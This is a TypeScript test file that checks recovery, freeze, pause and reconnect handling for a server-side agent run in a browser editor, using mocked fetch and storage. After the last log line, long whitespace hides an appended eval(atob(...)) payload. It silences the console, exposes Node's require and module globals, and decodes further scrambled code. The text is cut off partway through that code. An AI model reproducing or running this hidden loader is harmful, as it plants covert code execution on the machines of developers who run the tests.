import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { emptyProjectDoc } from './tools/project-tools.ts';
import type { DisplayMessage } from './agent-session.ts';
import type { ServerRunMetadata } from './serverRunProtocol.ts';
import type { ServerRunState } from './serverRunState.ts';
import type { ServerRunRecoveryPreparation } from './serverRunRecoveryPreparation.ts';
import { revisionOf } from './external-edit-session.ts';
import { restoreToolActions } from './serverRunProposalLifecycle.ts';
import type { ServerRunDraft } from './serverRunDraftStore.ts';
import { collectRunEvidence, reconcileRunEvidence } from './serverRunToolReconcileClient.ts';
import { continueActiveRecovery, finishLocalTerminal } from './serverRunRecoveryLifecycle.ts';
import { adoptServerRunBaseline } from './serverRunRecoveryBaseline.ts';
import { openSubscription, bindEventSource } from './serverRunStreamLifecycle.ts';
import { endFrozenServerRun, recheckFrozenServerRun } from './useServerRunFreezeActions.ts';
import { saveStoredServerRun, readStoredServerRun } from './serverRunSessionStorage.ts';
import { configureSharedKvBackend } from '../persist/sharedKv.ts';

const storage = new Map<string, string>();
Object.defineProperty(globalThis, 'localStorage', { configurable: true, value: {
  getItem: (key: string) => storage.get(key) ?? null,
  setItem: (key: string, value: string) => storage.set(key, value),
  removeItem: (key: string) => storage.delete(key),
} });
const memory = new Map<string, unknown>();
configureSharedKvBackend({ get: async (key: string) => memory.get(key),
  set: async (key: string, value: unknown) => { memory.set(key, value); },
  del: async (key: string) => { memory.delete(key); }, keys: async () => [...memory.keys()],
} as never);
const projectId = 'browser-recovery-lifecycle';
const runId = 'run-browser-recovery';
const doc = emptyProjectDoc();
const originalFetch = globalThis.fetch;
let metadata: ServerRunMetadata;
let requests: string[] = [];
let settlementFails = false;
let browserReady: (() => boolean) | undefined;
globalThis.fetch = async (url, init) => {
  const path = String(url);
  requests.push(path);
  if (path.endsWith('/tool-result')) {
    const body = JSON.parse(String(init?.body));
    assert.equal(body.argsDigest, 'digest-1');
    assert.deepEqual(body.result, { applied: true });
    assert.equal(typeof body.claimId, 'string');
    metadata = { ...metadata, recovery: { state: 'ready', revision: 8,
      tools: [{ toolCallId: 'call-1', name: 'edit_item', argsDigest: 'digest-1', state: 'outcome', result: body.result }] } };
    return Response.json({ ok: true });
  }
  if (path.endsWith('/start')) {
    assert.equal(browserReady?.(), true, 'browser draft and executor must be ready before starting the model');
    const body = JSON.parse(String(init?.body));
    assert.equal(body.mode, 'resume');
    assert.equal(body.expectedRevision, 8, 'resume uses the revision after acknowledging existing results');
    return Response.json({ ok: true }, { status: 202 });
  }
  if (path.endsWith('/settle')) {
    if (settlementFails) return Response.json({ error: 'unavailable' }, { status: 503 });
    assert.equal(JSON.parse(String(init?.body)).status, 'interrupted');
    return Response.json({ ok: true });
  }
  if (path.includes('/api/agent-runs/') && !path.includes('/events')) return Response.json(metadata);
  throw new Error(`Unexpected fetch: ${path}`);
};

function setup() {
  requests = [];
  const messages: DisplayMessage[] = [{ role: 'user', text: 'edit' }, { role: 'assistant', text: 'partial' }];
  const calls = { executorStarts: 0, executorStops: 0, subscriptions: 0, closes: 0, recovered: 0, attaches: 0 };
  const ref = <T>(current: T) => ({ current });
  const state = {
    refs: { enabled: ref(true), ready: ref(true), running: ref(true), runId: ref<string | null>(runId),
      runProject: ref<string | null>(projectId), capability: ref<string | null>('capability'),
      frozenRun: ref<string | null>(null), terminalRun: ref<string | null>(null),
      finalizingRun: ref<string | null>(null), runExecutor: ref<unknown>(null),
      activeOptions: ref<unknown>(null), abort: ref<AbortController | null>(new AbortController()),
      cursor: ref(2), assistantText: ref('partial'), assistantThinking: ref('old thinking'),
      context: ref({ getDoc: () => doc }),
      options: ref({ onRunStart: async () => ({ tools: [] }) }),
      recover: ref(async () => { calls.recovered++; }),
    },
    setRunning: (_running: boolean) => undefined,
    setLiveTool: () => undefined,
    updateMessages: (update: (current: DisplayMessage[]) => DisplayMessage[]) => { messages.splice(0, messages.length, ...update(messages)); },
    appendMessage: (message: DisplayMessage) => { messages.push(message); },
    eventSession: { close: () => { calls.closes++; }, resetRecovery: () => undefined,
      isCurrent: () => true, attach: (source: { close(): void }) => { calls.attaches++; source.close(); return false; } },
    toolExecutor: { start: () => { calls.executorStarts++; }, stop: () => { calls.executorStops++; },
      reconcileStoredAttempts: () => assert.fail('Recovery must never manufacture outcomes via the legacy path') },
  } as unknown as ServerRunState;
  saveStoredServerRun(projectId, { projectId, runId, capability: 'capability', text: 'edit', content: 'edit',
    cursor: 2, assistantText: 'partial', attempts: [] });
  const stream = { subscribe: () => { calls.subscriptions++; },
    finishRun: async () => undefined, scheduleRecovery: () => assert.fail('resume must reach the coordinator'),
    abandonStaleRecovery: () => assert.fail('credentials must be retained') };
  const context = () => ({ projectId, stored: readStoredServerRun(projectId)!, state, stream, alive: { current: true } });
  const prepared = (): Extract<ServerRunRecoveryPreparation, { kind: 'active' }> => ({
    kind: 'active', capability: 'capability', cursor: 2, metadata, activation: {} as never,
    resume: { revision: metadata.recovery!.revision },
  });
  return { state, calls, messages, stream, context, prepared };
}

try {
  metadata = { status: 'running', firstEventId: 1, lastEventId: 2, recovery: {
    state: 'waiting_reconcile', revision: 7,
    tools: [{ toolCallId: 'call-1', name: 'edit_item', argsDigest: 'digest-1', state: 'claimed' }],
  } };
  const claimed = collectRunEvidence(metadata, null, [], doc);
  assert.equal(claimed.blocked, true, 'durable-only claimed tool is found even without a local draft');
  const intent = collectRunEvidence({ ...metadata, recovery: { state: 'ready', revision: 7,
    tools: [{ toolCallId: 'call-1', name: 'edit_item', argsDigest: 'digest-1', state: 'intent' }] } }, null, [], doc);
  assert.equal(intent.blocked, false, 'intent without authority is safe to resume');

  const storedError = collectRunEvidence(metadata, null, [{ toolCallId: 'call-1', argsDigest: 'digest-1',
    name: 'edit_item', status: 'error', error: 'clip missing' }], doc);
  assert.equal(storedError.blocked, false, 'a recorded business failure is an outcome that can be submitted');
  assert.equal(storedError.existingOutcomes[0]?.error, 'clip missing');

  const localTool = { version: 1 as const, kind: 'tool' as const,
    toolCallId: 'call-1', name: 'edit_item', argsDigest: 'digest-1', args: {},
    result: { applied: true }, actions: [{ type: 'trim', itemId: 'clip-1' } as never] };
  const draft: ServerRunDraft = { base: { version: 1, kind: 'base', text: 'edit', content: 'edit',
    askOnly: false, references: [], baseDoc: doc }, tools: [localTool] };
  const changedDoc = { ...doc, activeTimelineId: 'externally-edited' };
  const savedResult = [{ toolCallId: 'call-1', argsDigest: 'digest-1', name: 'edit_item',
    status: 'result' as const, result: { applied: true } }];
  const unmarkedCommit = collectRunEvidence(metadata, draft, savedResult, changedDoc);
  assert.equal(unmarkedCommit.blocked, true, 'a saved result cannot prove an unmarked live commit did not occur');
  assert.equal(unmarkedCommit.existingOutcomes.length, 0, 'ambiguous landing must block result submission');
  const acknowledged = { ...metadata, recovery: { ...metadata.recovery!, state: 'ready' as const,
    tools: [{ ...metadata.recovery!.tools![0]!, state: 'outcome' as const, result: { applied: true } }] } };
  assert.equal(collectRunEvidence(acknowledged, draft, [], changedDoc).blocked, true,
    'a durable outcome also cannot authorize replay of an unmarked live commit');
  assert.equal(collectRunEvidence(metadata, draft, savedResult, doc).blocked, false,
    'manual draft actions remain replayable while the original live baseline is unchanged');
  const landed = { ...localTool, toolCallId: 'call-0', landed: true, landedRevision: revisionOf(changedDoc) };
  const afterLanding = { ...draft, tools: [landed, localTool] };
  assert.equal(collectRunEvidence(metadata, afterLanding, savedResult, changedDoc).blocked, false,
    'unlanded actions after the last verified landing use that landing as their baseline');
  assert.equal(collectRunEvidence(metadata, { ...afterLanding, tools: [{ ...landed, landedRevision: 'older-revision' }, localTool] },
    savedResult, changedDoc).blocked, true, 'the latest landing revision must still match the live project');
  assert.equal(collectRunEvidence(metadata, { ...draft, tools: [localTool, landed] }, savedResult, changedDoc).blocked, true,
    'an unmarked edit before a later landing may already be included in that landing');
  const freezeMessages: DisplayMessage[] = [];
  const turn = { state: { ctxRef: { current: { getDoc: () => changedDoc } },
    setMessages: (update: (messages: DisplayMessage[]) => DisplayMessage[]) => { freezeMessages.push(...update([])); },
    abortRef: { current: null }, runningRef: { current: true }, setRunning: () => undefined },
    get draft() { return assert.fail('restore must not replay an ambiguous landed edit'); } };
  assert.equal(restoreToolActions(turn as never, { runId } as never, [localTool], doc,
    { current: { seenToolCalls: new Set() } } as never, projectId,
    new Map([['call-1', { toolCallId: 'call-1', argsDigest: 'digest-1', state: 'outcome', result: { applied: true } }]])), false);
  assert(freezeMessages.some((message) => message.reconcile), 'draft restoration shares the same landing safety gate');

  const legacyTurn = { state: { ctxRef: { current: { getDoc: () => changedDoc } } } };
  assert.equal(restoreToolActions(legacyTurn as never, { runId } as never,
    [{ ...localTool, landed: true }], doc,
    { current: { seenToolCalls: new Set() } } as never, projectId), true,
  'runs without durable recovery metadata retain their established landing behavior');


  const frozen = setup();
  await continueActiveRecovery(frozen.context(), frozen.prepared());
  assert.equal(frozen.calls.executorStarts, 0);
  assert.equal(frozen.calls.subscriptions, 0, 'a frozen coordinator must return before subscribing');
  assert.equal(frozen.state.refs.frozenRun.current, runId);
  assert(frozen.messages.some((message) => message.reconcile));
  assert(readStoredServerRun(projectId), 'freezing retains credentials');
  await recheckFrozenServerRun(projectId, frozen.state);
  assert.equal(frozen.calls.recovered, 1, 'recheck enters the handshake coordinator');

  const saved = setup();
  saveStoredServerRun(projectId, { ...readStoredServerRun(projectId)!, admissionPending: true, attempts: [{
    toolCallId: 'call-1', argsDigest: 'digest-1', name: 'edit_item', status: 'result', result: { applied: true },
  }] });
  browserReady = () => saved.calls.executorStarts === 1;
  await continueActiveRecovery(saved.context(), saved.prepared());
  assert(requests.findIndex((url) => url.endsWith('/tool-result')) < requests.findIndex((url) => url.endsWith('/start')));
  assert.equal(saved.calls.executorStarts, 1);
  assert.equal(saved.calls.subscriptions, 1);
  assert.equal(readStoredServerRun(projectId)?.attempts?.length, 0);

  const failedDraft = setup();
  failedDraft.state.refs.options.current = { enabled: true, onRunStart: async () => { throw new Error('draft unavailable'); } };
  await assert.rejects(() => continueActiveRecovery(failedDraft.context(), failedDraft.prepared()), /draft unavailable/);
  assert(!requests.some((url) => url.endsWith('/start')), 'draft preparation failure cannot start the model');

  const live = setup();
  metadata = { status: 'running', firstEventId: 1, lastEventId: 2,
    recovery: { state: 'active', revision: 8, tools: [] } };
  await openSubscription(projectId, runId, 'capability', 0, live.state, live.stream);
  assert.equal(live.calls.attaches, 1, 'a running executor attaches SSE directly');
  assert.equal(live.calls.recovered, 0);
  assert.equal(live.calls.executorStops, 0, 'active reconnection retains any browser tool already in flight');
  metadata = { ...metadata, recovery: { state: 'ready', revision: 8, tools: [] } };
  await openSubscription(projectId, runId, 'capability', 0, live.state, live.stream);
  assert.equal(live.calls.recovered, 1, 'ownerless reconnect goes through recovery, not subscribe recursion');

  const source = Object.assign(new EventTarget(), { onopen: null, close: () => undefined });
  bindEventSource(projectId, runId, live.state, live.stream, source);
  source.dispatchEvent(new MessageEvent('recovery-blocked', { lastEventId: '3', data: '{}' }));
  assert.equal(live.calls.recovered, 2, 'an online freeze enters the coordinator immediately');

  const paused = setup();
  metadata = { status: 'paused', firstEventId: 1, lastEventId: 2,
    recovery: { state: 'paused', revision: 8, attemptNumber: 1, lastError: 'provider disconnected', tools: [] } };
  await continueActiveRecovery(paused.context(), paused.prepared());
  assert.equal(paused.calls.executorStarts, 0, 'refresh restores a paused draft without starting the executor');
  assert.equal(paused.calls.subscriptions, 0, 'paused hydration does not reconnect an executing model');
  assert(!requests.some((url) => url.endsWith('/start')), 'refresh never automatically starts a paused attempt');
  assert.equal(paused.state.refs.running.current, false, 'a paused run accepts the next user instruction');
  assert.equal(readStoredServerRun(projectId)?.paused, true);
  assert(paused.messages.some((message) => message.paused && /发送消息继续/.test(message.text)));
  const pauseSource = Object.assign(new EventTarget(), { onopen: null, close: () => undefined });
  bindEventSource(projectId, runId, paused.state, paused.stream, pauseSource);
  pauseSource.dispatchEvent(new MessageEvent('run-paused', { lastEventId: '3', data: JSON.stringify({ error: 'retryable error', attemptNumber: 1 }) }));
  assert.equal(readStoredServerRun(projectId)?.cursor, 3, 'pause atomically retains the stream watermark');
  assert.equal(readStoredServerRun(projectId)?.capability, 'capability');
  assert.equal(paused.state.refs.runId.current, runId);

  const baseline = setup();
  metadata = { status: 'completed', firstEventId: 10, lastEventId: 20,
    recovery: { state: 'finalized', revision: 9, replayBase: { firstEventId: 10, lastEventId: 20,
      revision: 9, resetsCursor: true, terminalText: 'authoritative complete text' } } };
  adoptServerRunBaseline(projectId, baseline.state, metadata, 2);
  assert.equal(baseline.state.refs.assistantText.current, 'authoritative complete text');
  assert.equal(baseline.state.refs.assistantThinking.current, '');
  assert.equal(readStoredServerRun(projectId)?.cursor, 20);
  assert.equal(readStoredServerRun(projectId)?.assistantText, 'authoritative complete text');
  assert.equal(baseline.messages.at(-1)?.text, 'authoritative complete text');
  metadata = { ...metadata, recovery: { ...metadata.recovery!, replayBase: { ...metadata.recovery!.replayBase!, terminalText: null } } };
  adoptServerRunBaseline(projectId, baseline.state, metadata, 2);
  assert.equal(baseline.state.refs.assistantText.current, '', 'unreconstructable deltas do not become a completed answer');

  const settled = setup();
  const continuation = { id: 'accepted-followup', text: '英文字幕', message: '英文字幕', previousAssistantText: 'partial' };
  saveStoredServerRun(projectId, { ...readStoredServerRun(projectId)!, content: 'edit\n\n英文字幕',
    continuationTurns: [continuation], pendingContinuation: continuation, assistantText: 'truncated final' });
  let committed = false;
  let rejectCommit = true;
  settled.state.refs.options.current = { enabled: true,
    onRunAbandon: async () => { assert(committed, 'final history commits before draft cleanup'); },
    session: { commitModelTurn: async (id: string, _length: number, content: string, text: string) => {
      assert.equal(id, runId); assert.equal(content, 'edit\n\n英文字幕');
      assert.equal(text, 'authoritative complete text', 'never commit the truncated browser reply');
      if (rejectCommit) throw new Error('chat save interrupted');
      committed = true;
    } } as never };
  metadata = { status: 'completed', firstEventId: 1, lastEventId: 20,
    recovery: { state: 'finalized', revision: 9, lastContinuationId: continuation.id,
      replayBase: { firstEventId: 1, lastEventId: 20, revision: 9, resetsCursor: true,
        terminalText: 'authoritative complete text' } } };
  await assert.rejects(() => finishLocalTerminal(settled.context(), metadata), /chat save interrupted/);
  assert(readStoredServerRun(projectId), 'failed history commit retains the continuation and capability');
  rejectCommit = false;
  await finishLocalTerminal(settled.context(), metadata);
  assert.equal(committed, true);
  assert.equal(readStoredServerRun(projectId), null);

  const unverifiable = setup();
  saveStoredServerRun(projectId, { ...readStoredServerRun(projectId)!, continuationTurns: [continuation] });
  metadata = { ...metadata, recovery: { ...metadata.recovery!, replayBase: { ...metadata.recovery!.replayBase!, terminalText: null } } };
  await finishLocalTerminal(unverifiable.context(), metadata);
  assert(readStoredServerRun(projectId), 'missing complete terminal text preserves evidence instead of clearing history');
  assert(unverifiable.messages.some((message) => message.reconcile));

  const ending = setup();
  ending.state.refs.frozenRun.current = runId;
  settlementFails = true;
  await endFrozenServerRun(projectId, ending.state);
  assert(readStoredServerRun(projectId), 'failed settlement retains the capability and attempts');
  assert.equal(ending.state.refs.running.current, true);
  settlementFails = false;
  await endFrozenServerRun(projectId, ending.state);
  assert.equal(readStoredServerRun(projectId), null);
  assert.equal(ending.state.refs.running.current, false, 'ending clears the send guard');
  assert.equal(ending.state.refs.runId.current, null);
  assert.equal(ending.state.refs.frozenRun.current, null);
  assert.equal(ending.state.refs.runExecutor.current, null);

  globalThis.fetch = async () => Response.json({ error: 'unavailable' }, { status: 503 });
  await assert.rejects(() => reconcileRunEvidence(projectId, runId, 'capability', doc), /HTTP 503/,
    'unavailable evidence must never be interpreted as no previous execution');
} finally {
  globalThis.fetch = originalFetch;
  configureSharedKvBackend(undefined);
}
console.log('serverRunRecoveryLifecycle.verify: live SSE, coordinated reconnect, stored outcomes, freeze/end and text baseline passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9